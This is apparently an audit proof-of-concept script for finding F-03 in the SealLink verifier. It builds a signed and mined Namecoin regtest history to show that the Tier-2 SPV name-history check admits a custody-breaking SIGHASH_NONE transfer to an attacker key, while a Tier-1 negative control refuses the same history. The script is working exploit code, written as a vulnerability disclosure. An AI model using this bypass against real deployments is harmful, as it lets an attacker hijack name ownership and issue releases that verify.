#!/usr/bin/env python3
"""
PoC 03 — Class I (HIGH): Tier-2 SPV Custody-Break Bypass & Multi-Page Erasure (F-03 / H2-03)

Spec Citation:
  - spec/SPEC-02-ledger-and-names.md:145, 153 (SL-LDGR-007) — ALL SealLink layers, explicitly
    including Tier-1 AND Tier-2 SPV (`PROFILE-artifact-v1.md §3`), MUST enforce ONE unified
    authorship and custody continuity rule: custody continuity breaks on any non-`SIGHASH_ALL`
    change of `owner_policy` (`custody_broken = True`).
  - spec/SPEC-05-contracts-and-credentials.md:139 — Long-lived `ActorRegistrationPin` roots
    enforce `custody_broken == false`.
Code & Schema Citation:
  - tools/seallink_verifier.py:13119-13608 (`verify_tier2_name_history_page`) &
    schemas/profile-artifact.schema.json:130-147 (`NameHistoryCursor`) NEVER track, propagate,
    enforce, or return `custody_broken`!

Exploit:
  - Build a consensus-valid Namecoin regtest history for `id/spv-actor`:
      Block 1: Self-funded `OP_NAME_FIRSTUPDATE` owned by `P1` (`SIGHASH_ALL`).
      Block 2: **Custody-breaking** `OP_NAME_UPDATE` transferring `P1 -> P2` signed with
               `SIGHASH_NONE | SIGHASH_ANYONECANPAY` (`0x82` != `0x01`), breaking custody!
      Block 3: `SIGHASH_ALL` (`0x01`) self-update `P2 -> P2` writing `P2`'s role keys.
  - Split across Page 1 (Blocks 0..2, `has_more=True`) and Page 2 (Blocks 2..3, `has_more=False`)
    with valid BIP-143 ECDSA signatures, witness Merkle proofs, and mined regtest PoW headers.
  - Unmodified `Tier1Verifier.verify_tier2_name_history_page` (strict Draft 2020-12 JSON Schema
    validation enabled):
      * ADMITS Page 1 with `next_cursor` carrying ZERO `custody_broken` indicator;
      * ADMITS Page 2 with `writer_verified == True`, `final_owner_policy == P2`, and NO
        `custody_broken` field (single-page full history ALSO ADMITS with `writer_verified == True`!).

Negative Control:
  - The exact same 3-update lineage evaluated in Tier-1 `verify_issuer_role_at_height` with
    `require_custody_chain=True` (as used by Gatekeeper `ActorRegistrationPin`) is properly
    REFUSED with `NAME_WRITER_UNVERIFIED` because Block 2 broke custody continuity!
"""

from __future__ import annotations

import struct
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc03:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _ecdsa_der(z32: bytes, sk_b: bytes, sighash_byte: int = 0x01) -> bytes:
    d_i = int.from_bytes(sk_b, "big")
    k_i = int.from_bytes(sl.sha256(b"poc03-ecdsa:" + sk_b + z32 + bytes([sighash_byte])), "big") % (sl._N - 1) + 1
    rp_i = sl._point_mul(sl._G, k_i)
    assert rp_i is not None
    rv = rp_i[0] % sl._N
    sv_i = (pow(k_i, sl._N - 2, sl._N) * (int.from_bytes(z32, "big") + rv * d_i)) % sl._N
    if sv_i > sl._N // 2:
        sv_i = sl._N - sv_i

    def _du(x: int) -> bytes:
        b = x.to_bytes((x.bit_length() + 7) // 8 or 1, "big")
        b = (b"\x00" + b) if (b[0] & 0x80) else b
        return b"\x02" + bytes([len(b)]) + b

    bd = _du(rv) + _du(sv_i)
    return b"\x30" + bytes([len(bd)]) + bd + bytes([sighash_byte])


def _raw_tx(ver: int, vins: list[tuple[bytes, int, list[bytes]]], vouts: list[tuple[int, bytes]]) -> bytes:
    has_w = any(w for *_, w in vins)
    out = bytearray(struct.pack("<I", ver))
    if has_w:
        out.extend(b"\x00\x01")
    out.extend(sl._encode_varint(len(vins)))
    for ptx_le, pv, _ in vins:
        out.extend(ptx_le + struct.pack("<I", pv) + b"\x00" + struct.pack("<I", 0xFFFFFFFF))
    out.extend(sl._encode_varint(len(vouts)))
    for vs, sb in vouts:
        out.extend(struct.pack("<Q", vs) + sl._encode_varint(len(sb)) + sb)
    if has_w:
        for *_, wi in vins:
            out.extend(sl._encode_varint(len(wi)))
            for it in wi:
                out.extend(sl._encode_varint(len(it)) + it)
    out.extend(struct.pack("<I", 0))
    return bytes(out)


def _mine_rt(prev_hdr_b: bytes, mr_le: bytes, ntime_i: int) -> bytes:
    prev_le = sl.dsha256(prev_hdr_b)
    tgt = sl.bits_to_target(0x207FFFFF)
    for nc in range(50000):
        hb = struct.pack("<I32s32sIII", 0x00010004, prev_le, mr_le, ntime_i, 0x207FFFFF, nc)
        if int.from_bytes(sl.dsha256(hb)[::-1], "big") <= tgt:
            return hb
    raise AssertionError("failed to mine regtest header")


def _blk_spv(prev_hdr_b: bytes, h_i: int, ntime_i: int, prev_raw: bytes, tx_raw: bytes) -> tuple[bytes, dict[str, Any]]:
    tx_t = sl.parse_raw_tx(tx_raw)
    w_res = b"\x00" * 32
    w_comm = sl.dsha256(sl.dsha256(b"\x00" * 32 + tx_t["wtxid_le"]) + w_res)
    cb_raw = (
        struct.pack("<I", 1)
        + b"\x00\x01\x01"
        + (b"\x00" * 32)
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x02\x01"
        + bytes([h_i])
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x01"
        + struct.pack("<Q", 5000)
        + sl._encode_varint(38)
        + (b"\x6a\x24\xaa\x21\xa9\xed" + w_comm)
        + b"\x01\x20"
        + w_res
        + struct.pack("<I", 0)
    )
    cb_t = sl.parse_raw_tx(cb_raw)
    mr_le = sl.dsha256(cb_t["txid_le"] + tx_t["txid_le"])
    hb = _mine_rt(prev_hdr_b, mr_le, ntime_i)
    return hb, {
        "block_hash": sl.dsha256(hb)[::-1].hex(),
        "block_header_hex": hb.hex(),
        "block_height": h_i,
        "coinbase_merkle_branch": [tx_t["txid"]],
        "coinbase_tx_hex": cb_raw.hex(),
        "prevout_tx_hex": prev_raw.hex(),
        "tx_hex": tx_raw.hex(),
        "tx_index": 1,
        "txid_branch": [cb_t["txid"]],
        "wtxid_branch": ["00" * 32],
        "wtxid_coinbase_branch": [tx_t["wtxid"]],
    }


def main() -> None:
    rt_gen_hdr = struct.pack(
        "<I32s32sIII",
        1,
        b"\x00" * 32,
        bytes.fromhex("4a5e1e4baab89f3a32518a88c31bc87f618f76673e2cc77ab2127b7afdeda33b")[::-1],
        1296688602,
        0x207FFFFF,
        2,
    )
    rt_genesis = sl.dsha256(rt_gen_hdr)[::-1].hex()

    v_rt = sv.Tier1Verifier(
        pinned_network="regtest",
        pinned_genesis=rt_genesis,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )

    k_p1, k_p2, k_p2_role = _kp("p1-owner"), _kp("p2-attacker"), _kp("p2-role")
    p1_spk, _ = sl.compile_script_policy(k_p1["owner_pol"])
    p2_spk, _ = sl.compile_script_policy(k_p2["owner_pol"])
    p1_sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(k_p1["pk33"])) + b"\x88\xac"
    p2_sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(k_p2["pk33"])) + b"\x88\xac"

    name_str = "id/spv-actor"
    name_b = name_str.encode("utf-8")
    rand_b = b"\x55" * 20

    # Block 1: Honest self-funded OP_NAME_FIRSTUPDATE owned by P1 (SIGHASH_ALL = 0x01)
    nn_spk = sl.encode_name_output("NAME_NEW", p1_spk, hash20=sl.hash160(rand_b + name_b))
    nn_raw = _raw_tx(0x7100, [(b"\x44" * 32, 0, [])], [(1000, nn_spk)])
    nn_t = sl.parse_raw_tx(nn_raw)

    fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", p1_spk, name=name_b, rand=rand_b, value=b"")
    fu_u = sl.parse_raw_tx(_raw_tx(0x7100, [(nn_t["txid_le"], 0, [])], [(1000, fu_spk)]))
    fu_z = sl.compute_bip143_sighash(fu_u, 0, p1_sc, 1000, 0x01)
    fu_raw = _raw_tx(
        0x7100,
        [(nn_t["txid_le"], 0, [_ecdsa_der(fu_z, k_p1["sk"], 0x01), bytes.fromhex(k_p1["pk33"])])],
        [(1000, fu_spk)],
    )
    fu_t = sl.parse_raw_tx(fu_raw)
    h1, u1 = _blk_spv(rt_gen_hdr, 1, 1296688610, nn_raw, fu_raw)

    # Block 2: CUSTODY-BREAKING transfer P1 -> P2 using SIGHASH_NONE | ANYONECANPAY (0x82 != 0x01)!
    tr_spk = sl.encode_name_output("NAME_UPDATE", p2_spk, name=name_b, value=b"")
    tr_u = sl.parse_raw_tx(_raw_tx(0x7100, [(fu_t["txid_le"], 0, [])], [(1000, tr_spk)]))
    tr_z = sl.compute_bip143_sighash(tr_u, 0, p1_sc, 1000, 0x82)
    tr_raw = _raw_tx(
        0x7100,
        [(fu_t["txid_le"], 0, [_ecdsa_der(tr_z, k_p1["sk"], 0x82), bytes.fromhex(k_p1["pk33"])])],
        [(1000, tr_spk)],
    )
    tr_t = sl.parse_raw_tx(tr_raw)
    h2, u2 = _blk_spv(h1, 2, 1296688620, fu_raw, tr_raw)

    # Block 3: Attacker P2 performs a clean SIGHASH_ALL (0x01) self-update P2 -> P2 with role key
    p2_val = sl.jcs_encode({"link": {"release": k_p2_role["xonly"]}})
    su_spk = sl.encode_name_output("NAME_UPDATE", p2_spk, name=name_b, value=p2_val)
    su_u = sl.parse_raw_tx(_raw_tx(0x7100, [(tr_t["txid_le"], 0, [])], [(1000, su_spk)]))
    su_z = sl.compute_bip143_sighash(su_u, 0, p2_sc, 1000, 0x01)
    su_raw = _raw_tx(
        0x7100,
        [(tr_t["txid_le"], 0, [_ecdsa_der(su_z, k_p2["sk"], 0x01), bytes.fromhex(k_p2["pk33"])])],
        [(1000, su_spk)],
    )
    su_t = sl.parse_raw_tx(su_raw)
    h3, u3 = _blk_spv(h2, 3, 1296688630, tr_raw, su_raw)

    reg = {"txid": fu_t["txid"], "vout": 0}

    # POSITIVE EXPLOIT (A) — Multi-Page Tier-2 SPV Erasure:
    # Page 1 covers Blocks 0..2 (ending right after the custody-breaking 0x82 transfer P1 -> P2).
    p1_cur = {
        "entries_seen": 2,
        "height": 2,
        "name": name_str,
        "owner_policy": k_p2["owner_pol"],
        "registration": reg,
        "registration_height": 1,
        "tip_value_validated": True,
        "txid": tr_t["txid"],
        "vout": 0,
        "writer_verified": False,
    }
    p1_hdr_cp = {
        "block_hash": sl.dsha256(h2)[::-1].hex(),
        "epoch_start_time": 1296688602,
        "height": 2,
        "nbits_hex": f"{0x207FFFFF:08x}",
        "recent_11_times": [1296688602, 1296688610, 1296688620],
    }
    page1 = {
        "genesis": rt_genesis,
        "has_more": True,
        "headers": [
            {"header_hex": rt_gen_hdr.hex(), "height": 0},
            {"header_hex": h1.hex(), "height": 1},
            {"header_hex": h2.hex(), "height": 2},
        ],
        "limit": 2,
        "name": name_str,
        "network": "regtest",
        "next_cursor": p1_cur,
        "next_header_checkpoint": p1_hdr_cp,
        "registration": reg,
        "type": "seallink-tier2-name-history/1",
        "updates": [u1, u2],
    }
    r_p1 = v_rt.verify_tier2_name_history_page(page1, k_p2["owner_pol"], current_time=1296688660)
    assert r_p1.verdict == "ADMIT", f"Page 1 failed unexpectedly: {r_p1}"
    assert "custody_broken" not in r_p1.details["next_cursor"], "Unexpected custody_broken field in next_cursor"

    # Page 2 continues from Page 1's next_cursor (Blocks 2..3): Block 3 self-update restores writer_verified=True!
    page2 = {
        "cursor_height": 2,
        "cursor_owner_policy": k_p2["owner_pol"],
        "cursor_txid": tr_t["txid"],
        "cursor_vout": 0,
        "genesis": rt_genesis,
        "has_more": False,
        "headers": [
            {"header_hex": h2.hex(), "height": 2},
            {"header_hex": h3.hex(), "height": 3},
        ],
        "limit": 2,
        "name": name_str,
        "network": "regtest",
        "registration": reg,
        "type": "seallink-tier2-name-history/1",
        "updates": [u3],
    }
    r_p2 = v_rt.verify_tier2_name_history_page(
        page2,
        k_p2["owner_pol"],
        trusted_checkpoint=r_p1.details["next_header_checkpoint"],
        expected_cursor=r_p1.details["next_cursor"],
        current_time=1296688660,
    )
    assert r_p2.verdict == "ADMIT" and r_p2.details["writer_verified"] is True, (
        f"Expected Tier-2 Page 2 to ADMIT with writer_verified=True, got {r_p2}"
    )
    assert "custody_broken" not in r_p2.details, "Unexpected custody_broken field in Tier-2 result"

    # POSITIVE EXPLOIT (B) — Single-Page Tier-2 SPV ALSO bypasses custody_broken:
    full_page = {
        "genesis": rt_genesis,
        "has_more": False,
        "headers": [
            {"header_hex": rt_gen_hdr.hex(), "height": 0},
            {"header_hex": h1.hex(), "height": 1},
            {"header_hex": h2.hex(), "height": 2},
            {"header_hex": h3.hex(), "height": 3},
        ],
        "limit": 10,
        "name": name_str,
        "network": "regtest",
        "registration": reg,
        "type": "seallink-tier2-name-history/1",
        "updates": [u1, u2, u3],
    }
    r_full = v_rt.verify_tier2_name_history_page(full_page, k_p2["owner_pol"], current_time=1296688660)
    assert r_full.verdict == "ADMIT" and r_full.details["writer_verified"] is True, (
        f"Expected single-page Tier-2 SPV to ADMIT with writer_verified=True, got {r_full}"
    )

    # NEGATIVE CONTROL — Tier-1 verifier (`require_custody_chain=True`) catches the exact same custody break!
    b0_h = rt_genesis
    b1_h = sl.dsha256(h1)[::-1].hex()
    b2_h = sl.dsha256(h2)[::-1].hex()
    b3_h = sl.dsha256(h3)[::-1].hex()
    t1_chain = sv.ChainView({
        "network": "regtest",
        "genesis": rt_genesis,
        "tip_height": 3,
        "tip_hash": b3_h,
        "tip_header_time": 1296688630,
        "tip_first_sight": 1296688630,
        "now": 1296688660,
        "clock_watermark": 1296688600,
        "tip_median_time_past": 1296688620,
        "best_header_height": 3,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": 3, "hash": b3_h},
            "end": {"height": 3, "hash": b3_h},
        },
        "comparison_peers": [{"id": "p1", "height": 3, "hash_at_tip": b3_h, "healthy": True}],
        "blocks": {b0_h: 0, b1_h: 1, b2_h: 2, b3_h: 3},
        "block_times": {"0": 1296688602, "1": 1296688610, "2": 1296688620, "3": 1296688630},
        "names": {
            name_str: {
                "registration": reg,
                "updates": [
                    {
                        "confirmed_height": 1,
                        "block_hash": b1_h,
                        "block_time": 1296688610,
                        "firstupdate_self_funded": True,
                        "op": "NAME_FIRSTUPDATE",
                        "output_script_hex": fu_spk.hex(),
                        "owner_policy": k_p1["owner_pol"],
                        "txid": fu_t["txid"],
                        "vout": 0,
                    },
                    {
                        "confirmed_height": 2,
                        "block_hash": b2_h,
                        "block_time": 1296688620,
                        "op": "NAME_UPDATE",
                        "output_script_hex": tr_spk.hex(),
                        "owner_policy": k_p2["owner_pol"],
                        "prev_input": {
                            "sighash_bytes": [0x82],
                            "txid": fu_t["txid"],
                            "vout": 0,
                            "witness_policy": k_p1["owner_pol"],
                        },
                        "txid": tr_t["txid"],
                        "vout": 0,
                    },
                    {
                        "confirmed_height": 3,
                        "block_hash": b3_h,
                        "block_time": 1296688630,
                        "op": "NAME_UPDATE",
                        "output_script_hex": su_spk.hex(),
                        "owner_policy": k_p2["owner_pol"],
                        "prev_input": {
                            "sighash_bytes": [0x01],
                            "txid": tr_t["txid"],
                            "vout": 0,
                            "witness_policy": k_p2["owner_pol"],
                        },
                        "txid": su_t["txid"],
                        "vout": 0,
                    },
                ],
            }
        },
        "txs": {},
    })
    rel_payload = {
        "artifact_identity": {"digest": sl.sha256(b"bin").hex(), "scheme": "sha256"},
        "genesis": rt_genesis,
        "issuer": {
            "name": name_str,
            "owner_policy": k_p2["owner_pol"],
            "registration": reg,
            "role_policy": {"m": 1, "pks": [k_p2_role["xonly"]]},
        },
        "lifecycle": "eternal",
        "network": "regtest",
        "product_id": "org.example/app",
        "release_seq": 1,
        "released_at": 1296688635,
        "target_sha256": sl.artifact_target_id({"digest": sl.sha256(b"bin").hex(), "scheme": "sha256"}),
        "type": "seallink-release/1",
        "version_str": "1.0.0",
    }
    rel_sig = sl.schnorr_sign(sl.signing_digest(rel_payload), k_p2_role["sk"], b"\x00" * 32)
    rel_env = {
        "payload": rel_payload,
        "signatures": {"policy": {"m": 1, "pks": [k_p2_role["xonly"]]}, "sigs": [{"pk": k_p2_role["xonly"], "sig": rel_sig}]},
    }
    t1_err = v_rt.verify_issuer_role_at_height(
        rel_payload["issuer"], rel_env, "release", 3, t1_chain, require_custody_chain=True
    )
    assert t1_err == "NAME_WRITER_UNVERIFIED", f"Expected Tier-1 custody break refusal NAME_WRITER_UNVERIFIED, got {t1_err}"

    print("[PASS] PoC 03 (F-03 / H2-03): CONFIRMED Class I exploit — Tier-2 SPV completely omits & erases")
    print("       custody_broken across non-SIGHASH_ALL transfer P1 -> P2 (both multi-page & single-page)!")
    print(f"       Tier-2 Page 2 verdict: {r_p2.verdict} (writer_verified={r_p2.details['writer_verified']}) | Tier-1 control: REFUSE/{t1_err}")


if __name__ == "__main__":
    main()
